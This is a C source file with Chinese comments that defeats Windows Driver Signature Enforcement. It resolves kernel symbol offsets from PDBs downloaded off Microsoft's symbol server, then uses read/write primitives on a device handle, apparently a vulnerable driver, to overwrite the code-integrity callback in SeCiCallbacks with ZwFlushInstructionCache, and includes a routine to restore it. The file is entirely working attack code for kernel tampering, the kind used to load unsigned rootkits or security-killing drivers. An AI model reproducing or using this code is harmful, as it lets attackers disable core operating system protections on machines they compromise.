#include <shlwapi.h>
#include <psapi.h>
#include <dbghelp.h>
#include <urlmon.h>

typedef struct {
    DWORD sig;
    GUID g;
    DWORD age;
    CHAR n[1];
} CV_INFO_PDB70;

static DWORD64 DseOrigCallback = 0;
static DWORD64 DseTarget = 0;
static DWORD64 DseSafe = 0;

// ============================================================================
// PE 解析辅助
// ============================================================================

// RVA 转文件偏移：遍历节表找到包含该 RVA 的节
static DWORD RvaToOff(PIMAGE_NT_HEADERS nt, DWORD rva) {
    PIMAGE_SECTION_HEADER s = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (rva >= s[i].VirtualAddress && rva < s[i].VirtualAddress + s[i].Misc.VirtualSize) {
            return rva - s[i].VirtualAddress + s[i].PointerToRawData;
        }
    }
    return 0;
}

// ============================================================================
// 内核信息获取
// ============================================================================

// 通过 K32EnumDeviceDrivers 获取内核基址和文件路径，
// 处理 \SystemRoot\ 和 \??\ 前缀转换为完整文件路径
static BOOL GetKernelInfo(DWORD64* base, WCHAR* path) {
    HLOCAL dm = LocalAlloc(LPTR, 1024 * sizeof(LPVOID));
    if (!dm) return FALSE;
    LPVOID* drv = (LPVOID*)dm;
    DWORD need;
    if (!K32EnumDeviceDrivers(drv, 1024 * sizeof(LPVOID), &need)) {
        LocalFree(dm);
        return FALSE;
    }
    *base = (DWORD64)drv[0];
    HLOCAL pm = LocalAlloc(LPTR, MAX_PATH * 2);
    if (!pm) {
        LocalFree(dm);
        return FALSE;
    }
    WCHAR* p = (WCHAR*)pm;
    if (!K32GetDeviceDriverFileNameW(drv[0], p, MAX_PATH)) {
        LocalFree(pm);
        LocalFree(dm);
        return FALSE;
    }
    BOOL ok = FALSE;
    HLOCAL wm = NULL;
    if (StrStrW(p, L"\\SystemRoot\\") == p) {
        wm = LocalAlloc(LPTR, MAX_PATH * 2);
        if (wm) {
            WCHAR* w = (WCHAR*)wm;
            if (GetWindowsDirectoryW(w, MAX_PATH)) {
                lstrcpyW(path, w);
                lstrcatW(path, p + 11);
                ok = TRUE;
            }
        }
    }
    else if (StrStrW(p, L"\\??\\") == p) {
        lstrcpyW(path, p + 4);
        ok = TRUE;
    }
    else {
        lstrcpyW(path, p);
        ok = TRUE;
    }
    if (wm) LocalFree(wm);
    LocalFree(pm);
    LocalFree(dm);
    return ok;
}

// ============================================================================
// PDB 符号解析
// 优先使用 PDB 符号精确解析 SeCiCallbacks 和 ZwFlushInstructionCache 偏移
// PDB 不存在时从符号服务器下载
// ============================================================================

// 构建本地 PDB 符号存储路径：临时目录\dbg\sym\<name>\<guid>\<name>
static VOID GetPdbPath(CONST WCHAR* name, CONST WCHAR* guid, WCHAR* out) {
    WCHAR tmp[MAX_PATH];
    GetTempPathW(MAX_PATH, tmp);
    lstrcpyW(out, tmp);
    lstrcatW(out, L"dbg\\sym\\");
    lstrcatW(out, name);
    lstrcatW(out, L"\\");
    lstrcatW(out, guid);
    lstrcatW(out, L"\\");
    lstrcatW(out, name);
}

// 从 PE 文件的 CodeView 调试目录中提取 PDB 文件名和 GUID 签名
static BOOL GetPdbInfo(CONST WCHAR* pe, WCHAR* name, WCHAR* guid) {
    HANDLE f = CreateFileW(pe, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return FALSE;
    HANDLE m = CreateFileMappingW(f, nullptr, PAGE_READONLY, 0, 0, nullptr);
    LPVOID base = m ? MapViewOfFile(m, FILE_MAP_READ, 0, 0, 0) : nullptr;
    BOOL ok = FALSE;
    if (base) {
        BYTE* b = (BYTE*)base;
        PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(b + ((PIMAGE_DOS_HEADER)base)->e_lfanew);
        DWORD dr = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_DEBUG].VirtualAddress;
        DWORD ds = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_DEBUG].Size;
        if (dr && ds) {
            DWORD off = RvaToOff(nt, dr);
            if (off) {
                for (DWORD i = 0; i < ds / sizeof(IMAGE_DEBUG_DIRECTORY); i++) {
                    PIMAGE_DEBUG_DIRECTORY d = (PIMAGE_DEBUG_DIRECTORY)(b + off);
                    if (d[i].Type != IMAGE_DEBUG_TYPE_CODEVIEW) continue;
                    CV_INFO_PDB70* cv = (CV_INFO_PDB70*)(b + d[i].PointerToRawData);
                    if (cv->sig != 0x53445352) continue;
                    WCHAR buf[64];
                    swprintf(buf, 64, L"%08X%04X%04X%02X%02X%02X%02X%02X%02X%02X%02X%X",
                        cv->g.Data1, cv->g.Data2, cv->g.Data3,
                        cv->g.Data4[0], cv->g.Data4[1], cv->g.Data4[2],
                        cv->g.Data4[3], cv->g.Data4[4], cv->g.Data4[5],
                        cv->g.Data4[6], cv->g.Data4[7], cv->age);
                    lstrcpyW(guid, buf);
                    INT len = MultiByteToWideChar(CP_UTF8, 0, (LPCSTR)cv->n, -1, nullptr, 0);
                    if (len > 0) {
                        WCHAR* wb = (WCHAR*)LocalAlloc(LPTR, len * 2);
                        if (wb) {
                            MultiByteToWideChar(CP_UTF8, 0, (LPCSTR)cv->n, -1, wb, len);
                            WCHAR* pos = wcsrchr(wb, L'\\');
                            if (!pos) pos = wcsrchr(wb, L'/');
                            lstrcpyW(name, pos ? pos + 1 : wb);
                            LocalFree(wb);
                        }
                    }
                    ok = TRUE;
                    break;
                }
            }
        }
    }
    if (base) UnmapViewOfFile(base);
    if (m) CloseHandle(m);
    CloseHandle(f);
    return ok;
}

// 清理 DbgHelp 符号会话（仅在已初始化时执行）
static VOID SymCleanup2(BOOL* symInit) {
    if (*symInit) {
        SymCleanup(GetCurrentProcess());
        *symInit = FALSE;
    }
}

// 加载 PDB 文件，通过 DbgHelp 解析 SeCiCallbacks 和 ZwFlushInstructionCache 偏移
static BOOL CalcOffsets(CONST WCHAR* pdb, DWORD64* offSeCi, DWORD64* offZw) {
    HLOCAL dm = LocalAlloc(LPTR, MAX_PATH * 2);
    HLOCAL sm = LocalAlloc(LPTR, MAX_PATH * 2);
    HLOCAL bm = LocalAlloc(LPTR, sizeof(SYMBOL_INFOW) + MAX_SYM_NAME * 2);
    if (!dm || !sm || !bm) {
        if (dm) LocalFree(dm);
        if (sm) LocalFree(sm);
        if (bm) LocalFree(bm);
        return FALSE;
    }
    WCHAR* dir = (WCHAR*)dm;
    WCHAR* sp = (WCHAR*)sm;
    PSYMBOL_INFOW sym = (PSYMBOL_INFOW)bm;
    __stosb((PBYTE)sym, 0, sizeof(SYMBOL_INFOW) + MAX_SYM_NAME * 2);
    sym->SizeOfStruct = sizeof(SYMBOL_INFOW);
    sym->MaxNameLen = MAX_SYM_NAME;
    BOOL symInit = FALSE;
    SymCleanup2(&symInit);
    BOOL ok = FALSE;
    DWORD64 base = 0x140000000;
    WCHAR* pos = nullptr;
    DWORD64 mod = 0;
    if (!pdb) goto done;
    lstrcpyW(dir, pdb);
    pos = wcsrchr(dir, L'\\');
    if (!pos) pos = wcsrchr(dir, L'/');
    if (pos) *pos = L'\0';
    lstrcpyW(sp, L"SRV*");
    lstrcatW(sp, dir);
    SymSetOptions(SymGetOptions() | SYMOPT_UNDNAME | SYMOPT_DEFERRED_LOADS | SYMOPT_CASE_INSENSITIVE);
    if (!SymInitializeW(GetCurrentProcess(), sp, FALSE)) goto done;
    symInit = TRUE;
    mod = SymLoadModuleExW(GetCurrentProcess(), nullptr, pdb, nullptr, base, 0, nullptr, 0);
    if (!mod) {
        SymCleanup2(&symInit);
        goto done;
    }
    *offSeCi = 0;
    *offZw = 0;
    if (SymFromNameW(GetCurrentProcess(), L"SeCiCallbacks", sym)) *offSeCi = sym->Address - base;
    if (SymFromNameW(GetCurrentProcess(), L"ZwFlushInstructionCache", sym)) *offZw = sym->Address - base;
    SymUnloadModule64(GetCurrentProcess(), mod);
    ok = *offSeCi && *offZw;
    SymCleanup2(&symInit);
done:
    LocalFree(dm);
    LocalFree(sm);
    LocalFree(bm);
    return ok;
}

// 从 PDB 获取偏移：本地存在则直接解析，不存在则从符号服务器下载后解析
static BOOL PdbOffsets(CONST WCHAR* kernel, DWORD64* offSeCi, DWORD64* offZw) {
    HLOCAL nm = LocalAlloc(LPTR, MAX_PATH * 2);
    HLOCAL gm = LocalAlloc(LPTR, 64 * 2);
    HLOCAL pm = LocalAlloc(LPTR, MAX_PATH * 2);
    if (!nm || !gm || !pm) {
        if (nm) LocalFree(nm);
        if (gm) LocalFree(gm);
        if (pm) LocalFree(pm);
        return FALSE;
    }
    WCHAR* name = (WCHAR*)nm;
    WCHAR* guid = (WCHAR*)gm;
    WCHAR* path = (WCHAR*)pm;
    __stosb((PBYTE)name, 0, MAX_PATH * 2);
    __stosb((PBYTE)guid, 0, 64 * 2);
    __stosb((PBYTE)path, 0, MAX_PATH * 2);
    BOOL ok = FALSE;
    WCHAR* pos = nullptr;
    HRESULT hr = S_FALSE;
    if (!GetPdbInfo(kernel, name, guid)) {
        printf("[-] failed to read kernel PDB info\n");
        goto done;
    }
    GetPdbPath(name, guid, path);
    if (PathFileExistsW(path)) {
        printf("[*] using local PDB cache\n");
        ok = CalcOffsets(path, offSeCi, offZw);
        goto done;
    }
    WCHAR dir[MAX_PATH];
    lstrcpyW(dir, path);
    pos = wcsrchr(dir, L'\\');
    if (!pos) pos = wcsrchr(dir, L'/');
    if (pos) *pos = L'\0';
    for (WCHAR* p = dir + 3; *p; p++) {
        if (*p != L'\\') continue;
        *p = L'\0';
        CreateDirectoryW(dir, nullptr);
        *p = L'\\';
    }
    CreateDirectoryW(dir, nullptr);
    WCHAR url[1024];
    lstrcpyW(url, L"https://msdl.microsoft.com/download/symbols/");
    lstrcatW(url, name);
    lstrcatW(url, L"/");
    lstrcatW(url, guid);
    lstrcatW(url, L"/");
    lstrcatW(url, name);
    printf("[*] downloading PDB from the Microsoft symbol server\n");
    CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED | COINIT_DISABLE_OLE1DDE);
    hr = URLDownloadToFileW(nullptr, url, path, 0, nullptr);
    CoUninitialize();
    if (hr == S_OK) ok = CalcOffsets(path, offSeCi, offZw);
    else printf("[-] PDB download failed: 0x%08lX\n", (unsigned long)hr);
done:
    LocalFree(nm);
    LocalFree(gm);
    LocalFree(pm);
    return ok;
}

// 获取 SeCiCallbacks 和 ZwFlushInstructionCache 偏移（仅 PDB 符号解析）
static BOOL GetSymbolOffsets(CONST WCHAR* kernel, DWORD64* offSeCi, DWORD64* offZw) {
    return PdbOffsets(kernel, offSeCi, offZw);
}

// ============================================================================
// DSE 禁用/恢复主函数
// ============================================================================

// 禁用 DSE：将 SeCiCallbacks+0x20 处的签名验证回调替换为 ZwFlushInstructionCache
BOOL DisableDSE(HANDLE hDev) {
    DWORD64 base;
    WCHAR path[MAX_PATH];
    if (!GetKernelInfo(&base, path)) {
        printf("[-] GetKernelInfo failed\n");
        return FALSE;
    }
    printf("[+] kernel base: 0x%llX\n", base);
    DWORD64 ci, zw;
    if (!GetSymbolOffsets(path, &ci, &zw) || !ci || !zw || ci > 0xFFFFFF || zw > 0xFFFFFF) {
        printf("[-] symbol offset resolution failed\n");
        return FALSE;
    }
    printf("[+] SeCiCallbacks: 0x%llX ZwFlushInstructionCache: 0x%llX\n", ci, zw);
    DseTarget = base + ci + 0x20;
    DseSafe = base + zw;
    DWORD64 cur;
    if (!CorRead64(hDev, DseTarget, &cur)) return FALSE;
    // 已禁用：原始回调指针已在内存中
    if (cur == DseSafe) return DseOrigCallback != 0;
    // 值不在内核地址范围，跳过
    if (cur < 0xFFFFF80000000000ULL) return FALSE;
    DseOrigCallback = cur;
    if (!CorWrite64(hDev, DseTarget, DseSafe)) return FALSE;
    Sleep(50);
    // 验证写入是否生效
    DWORD64 v;
    if (!CorRead64(hDev, DseTarget, &v) || v != DseSafe) {
        CorWrite64(hDev, DseTarget, cur);
        return FALSE;
    }
    return TRUE;
}

// 恢复 DSE：将原始回调指针写回 SeCiCallbacks+0x20
BOOL RestoreDSE(HANDLE hDev) {
    // 未禁用过 DSE，无需恢复
    if (!DseOrigCallback) return FALSE;
    DWORD64 cur;
    if (!CorRead64(hDev, DseTarget, &cur)) return FALSE;
    // 已恢复
    if (cur == DseOrigCallback) {
        DseOrigCallback = 0;
        return TRUE;
    }
    // 当前值既非 safe 也非原始值，视为已恢复
    if (cur != DseSafe) {
        DseOrigCallback = 0;
        return TRUE;
    }
    // 写回原始回调
    if (!CorWrite64(hDev, DseTarget, DseOrigCallback)) return FALSE;
    Sleep(50);
    DWORD64 v;
    if (!CorRead64(hDev, DseTarget, &v) || v != DseOrigCallback) return FALSE;
    Sleep(100);
    DWORD64 v2;
    if (!CorRead64(hDev, DseTarget, &v2) || v2 != DseOrigCallback) return FALSE;
    DseOrigCallback = 0;
    return TRUE;
}